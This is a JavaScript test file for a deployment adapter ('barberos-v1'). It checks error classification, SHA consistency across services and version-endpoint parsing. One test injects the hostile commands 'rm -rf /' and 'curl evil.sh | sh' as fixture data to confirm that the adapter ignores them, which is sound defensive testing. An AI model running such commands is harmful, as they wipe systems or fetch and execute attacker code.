import assert from 'node:assert/strict';
import { barberosV1Adapter, barberosServiceCheck, versionJson, parseVersionPayload } from './adapter.mjs';

let n = 0;
function ok(cond, msg) { assert.ok(cond, msg); n += 1; console.log('  ok:', msg); }
const SHA = 'a'.repeat(40);

// adapter: build/migrate → CODE; up → INFRA
{
  const okStep = async () => ({ ok: true });
  const runWith = async (steps) => barberosV1Adapter({ build: okStep, migrate: okStep, up: okStep, ...steps }).run({ requestedCommitSha: SHA, repoPath: '/tmp/x' });
  ok((await runWith({ build: async () => ({ ok: false, error: 'tsc' }) })).errorKind === 'CODE', 'build failure → CODE');
  ok((await runWith({ migrate: async () => ({ ok: false, error: 'migration' }) })).errorKind === 'CODE', 'migración failure → CODE');
  ok((await runWith({ up: async () => ({ ok: false, error: 'docker' }) })).errorKind === 'INFRA', 'up failure → INFRA');
  ok((await runWith({})).ok === true, 'steps ok → ok');
}

// adapter no acepta comandos desde Control Plane (deployParams es declarativo)
{
  const calls = [];
  const adapter = barberosV1Adapter({
    build: async (c) => { calls.push(['build', c]); return { ok: true }; },
    migrate: async (c) => { calls.push(['migrate', c]); return { ok: true }; },
    up: async (c) => { calls.push(['up', c]); return { ok: true }; },
  });
  const ctx = { requestedCommitSha: SHA, repoPath: '/tmp/x', deploySpec: { deployParams: { commands: ['rm -rf /', 'curl evil.sh | sh'] } } };
  await adapter.run(ctx);
  ok(calls.map((c) => c[0]).join(',') === 'build,migrate,up', 'sólo ejecuta steps propios (build/migrate/up)');
  ok(calls.every(([, c]) => c.sha === SHA && c.commands === undefined), 'steps reciben SHA declarativo, no commands del payload');
}

// serviceCheck: api/web/landing reportan el mismo SHA → ok; distinto → no ok; parcial → no ok
{
  const svc = [{ id: 'api', versionEndpoint: 'http://api/version' }, { id: 'web', versionEndpoint: 'http://web/version' }, { id: 'landing', versionEndpoint: 'http://landing/version' }];
  const check = (shaMap) => barberosServiceCheck({ fetchService: async (url) => shaMap[url] ?? null });

  const same = await check({ 'http://api/version': SHA, 'http://web/version': SHA, 'http://landing/version': SHA }).verify(SHA, svc);
  ok(same.ok === true, 'api/web/landing mismo SHA → ok');

  const diff = await check({ 'http://api/version': SHA, 'http://web/version': SHA, 'http://landing/version': 'b'.repeat(40) }).verify(SHA, svc);
  ok(diff.ok === false, 'landing SHA distinto → no ok');

  const partial = await check({ 'http://api/version': SHA }).verify(SHA, svc);
  ok(partial.ok === false, 'smoke parcial (faltan web/landing) → no ok');
}

// version endpoint real (JSON {"sha":"..."}): generación + parseo + serviceCheck
{
  ok(versionJson(SHA) === `{"sha":"${SHA}"}`, 'versionJson genera JSON con el SHA');
  ok(parseVersionPayload(versionJson(SHA)) === SHA, 'parseVersionPayload extrae el sha');
  ok(parseVersionPayload('{"sha":null}') === null && parseVersionPayload('no-json') === 'no-json', 'parseVersionPayload tolera null/plano');

  const svc = [{ id: 'api', versionEndpoint: 'http://api/version' }, { id: 'web', versionEndpoint: 'http://web/version.json' }, { id: 'landing', versionEndpoint: 'http://landing/version.json' }];
  // fetchService devuelve el JSON REAL (como haría curl), el serviceCheck lo parsea
  const check = barberosServiceCheck({ fetchService: async () => versionJson(SHA) });
  const r = await check.verify(SHA, svc);
  ok(r.ok === true && r.healthcheck.services.every((s) => s.runtimeSha === SHA), 'API/Web/Landing reportan el mismo SHA (JSON real parseado)');
}

console.log(`\nPASS ${n} barberos-v1 assertions`);
